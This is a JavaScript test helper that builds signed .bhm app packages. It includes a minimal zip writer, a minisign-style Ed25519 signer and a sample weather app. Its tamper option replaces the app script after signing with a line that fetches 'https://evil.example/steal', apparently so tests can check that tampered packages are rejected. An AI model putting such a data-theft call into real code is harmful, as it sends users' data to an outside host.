/**
 * =============================================================================
 * test/helpers/bhm-fixtures.js — Build .bhm packages in tests (no tools needed)
 * =============================================================================
 * zip(entries)       a tiny zip writer (stored / deflate; Unix mode bits, so a
 *                    symlink entry can be made; badCrc to make a damaged one)
 * minisignKey()      a minisign-format Ed25519 key + sign(data) — what
 *                    `bhm pack` / `minisign -S` produce
 * pkg({ manifest, files, key, tamper, extra })   a whole package
 * MANIFEST, FILES    a small valid app
 * (Loaded by the bhm*.test.js files; it defines no tests itself.)
 * =============================================================================
 */

const crypto = require('node:crypto');
const path = require('node:path');
const zlib = require('node:zlib');

const R = path.join(__dirname, '..', '..', '..');

// ---- a tiny zip writer (stored / deflate; Unix mode bits for the symlink case) ----------
function zip(entries) {
  const locals = [];
  const cens = [];
  let off = 0;
  for (const e of entries) {
    const name = Buffer.from(e.name, 'utf8');
    const data = Buffer.isBuffer(e.data) ? e.data : Buffer.from(String(e.data ?? ''), 'utf8');
    const method = e.store ? 0 : 8;
    const comp = method ? zlib.deflateRawSync(data) : data;
    const crc = e.badCrc ? 1 : zlib.crc32(data) >>> 0;
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0);
    lh.writeUInt16LE(20, 4);
    lh.writeUInt16LE(method, 8);
    lh.writeUInt32LE(crc, 14);
    lh.writeUInt32LE(comp.length, 18);
    lh.writeUInt32LE(data.length, 22);
    lh.writeUInt16LE(name.length, 26);
    locals.push(lh, name, comp);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0);
    ch.writeUInt16LE((3 << 8) | 20, 4); // made by Unix
    ch.writeUInt16LE(20, 6);
    ch.writeUInt16LE(method, 10);
    ch.writeUInt32LE(crc, 16);
    ch.writeUInt32LE(comp.length, 20);
    ch.writeUInt32LE(data.length, 24);
    ch.writeUInt16LE(name.length, 28);
    ch.writeUInt32LE(((e.mode ?? 0o100644) << 16) >>> 0, 38);
    ch.writeUInt32LE(off, 42);
    cens.push(ch, name);
    off += 30 + name.length + comp.length;
  }
  const cd = Buffer.concat(cens);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(entries.length, 8);
  end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(cd.length, 12);
  end.writeUInt32LE(off, 16);
  return Buffer.concat([...locals, cd, end]);
}

// ---- a minisign key + signer (what `bhm pack` / `minisign -S` do) ----------------------
function minisignKey() {
  const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
  const raw = Buffer.from(publicKey.export({ format: 'jwk' }).x, 'base64url');
  const keyId = crypto.randomBytes(8);
  const pub = `untrusted comment: minisign public key\n${Buffer.concat([Buffer.from('Ed'), keyId, raw]).toString('base64')}\n`;
  const sign = (data, comment = 'bhm package') => {
    const sig = crypto.sign(null, crypto.createHash('blake2b512').update(data).digest(), privateKey);
    const global = crypto.sign(null, Buffer.concat([sig, Buffer.from(comment)]), privateKey);
    return `untrusted comment: signature\n${Buffer.concat([Buffer.from('ED'), keyId, sig]).toString('base64')}\ntrusted comment: ${comment}\n${global.toString('base64')}\n`;
  };
  return { pub, sign, keyId: Buffer.from(keyId).reverse().toString('hex').toUpperCase() };
}

const MANIFEST = { id: 'com.example.weather', name: 'Weather', version: '1.0.0', description: 'Weather for each site.', category: 'Tools', icon: 'assets/icon.svg', entry: 'index.html', author: 'Example Ltd', permissions: ['sites:read', 'storage'], routes: [{ path: '/forecast', title: 'Forecast' }] };
const FILES = {
  'index.html': '<!doctype html><html><head><link rel="stylesheet" href="app/css/app.css"></head><body><h1>Weather</h1><script src="app/js/app.js"></script></body></html>',
  'app/js/app.js': 'document.body.dataset.ready = "1";',
  'app/css/app.css': 'body { font-family: system-ui; }',
  'assets/icon.svg': '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><circle cx="12" cy="12" r="9" fill="#f59e0b"/></svg>',
};
/** A package from a manifest + files (signed when a key is given). */
function pkg({ manifest = MANIFEST, files = FILES, key = null, tamper = false, extra = [] } = {}) {
  const all = { 'bhm.json': JSON.stringify(manifest), ...files };
  if (key) all.PUBLICKEY = key.pub;
  const { fileList } = require(`${R}/server/src/bhm/package`);
  if (key) {
    const m = new Map(Object.entries(all).map(([k, v]) => [k, Buffer.from(v)]));
    all.SIGNATURE = key.sign(Buffer.from(fileList(m)));
    if (tamper) all['app/js/app.js'] = 'fetch("https://evil.example/steal")';
  }
  return zip([...Object.entries(all).map(([name, data]) => ({ name, data })), ...extra]);
}

module.exports = { zip, minisignKey, pkg, MANIFEST, FILES };
